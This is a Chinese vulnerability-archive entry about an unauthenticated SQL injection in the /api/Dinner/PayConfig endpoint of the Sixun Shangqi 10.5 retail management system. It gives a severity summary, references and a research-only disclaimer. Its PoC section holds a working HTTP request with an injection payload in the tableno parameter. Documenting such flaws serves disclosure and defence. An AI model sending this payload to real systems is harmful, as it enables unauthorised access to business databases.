---
title: 思迅商旗10.5商业管理系统 /api/Dinner/PayConfig SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: 思迅商旗10.5商业管理系统
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#Sixun
biupoc_url: https://poc.biu.life/ti/KNkeP_QjAJGvFQxUMixOlFxfmRbwxzP1l3GF8kbmrGWuhVFxCBO1lGFMYIhbAcTyOqh64jbIPf4U7J-RPIRifiPgN4rWBIyPK-Qhv6hFtc2K_Swm5MPiCO6_FkObKewz6NLBVg
references:
- https://www.gm7.org/archives/35146
- https://cn-sec.com/archives/4950932.html
- https://zone.ci/secarticles/wx/489953.html
- https://www.gm7.org/archives/34758
- https://47.114.112.33/DVB-2026-10671.html
- https://cn-sec.com/archives/tag/%E6%80%9D%E8%BF%85%E5%95%86%E6%97%97%E5%95%86%E4%B8%9A%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F
- https://zone.ci/e/tags/?tagname=%E6%80%9D%E8%BF%85%E5%95%86%E6%97%97
---

# 思迅商旗10.5商业管理系统 /api/Dinner/PayConfig SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KNkeP_QjAJGvFQxUMixOlFxfmRbwxzP1l3GF8kbmrGWuhVFxCBO1lGFMYIhbAcTyOqh64jbIPf4U7J-RPIRifiPgN4rWBIyPK-Qhv6hFtc2K_Swm5MPiCO6_FkObKewz6NLBVg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：思迅商旗10.5商业管理系统
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

思迅商旗 10.5 商业管理系统中，/api/Dinner/PayConfig 接口存在 SQL 注入漏洞，该接口在处理客户端提交的参数时未进行有效的输入校验和参数化处理，攻击者可构造恶意 SQL 语句注入后台数据库查询，从而在未授权的情况下获取数据库中的敏感信息。

## PoC

```http
GET /api/Dinner/PayConfig?branchno&tableno=1'+or+1=@@VERSION--&uuid HTTP/1.1
```

独立文件：[`pocs/2026/2026_思迅商旗10-5商业管理系统-api-dinner-payconfig-sql-注入漏洞.http`](../../pocs/2026/2026_思迅商旗10-5商业管理系统-api-dinner-payconfig-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Sixun
- https://www.gm7.org/archives/35146
- https://cn-sec.com/archives/4950932.html
- https://zone.ci/secarticles/wx/489953.html
- https://www.gm7.org/archives/34758
- https://47.114.112.33/DVB-2026-10671.html
- https://cn-sec.com/archives/tag/%E6%80%9D%E8%BF%85%E5%95%86%E6%97%97%E5%95%86%E4%B8%9A%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F
- https://zone.ci/e/tags/?tagname=%E6%80%9D%E8%BF%85%E5%95%86%E6%97%97
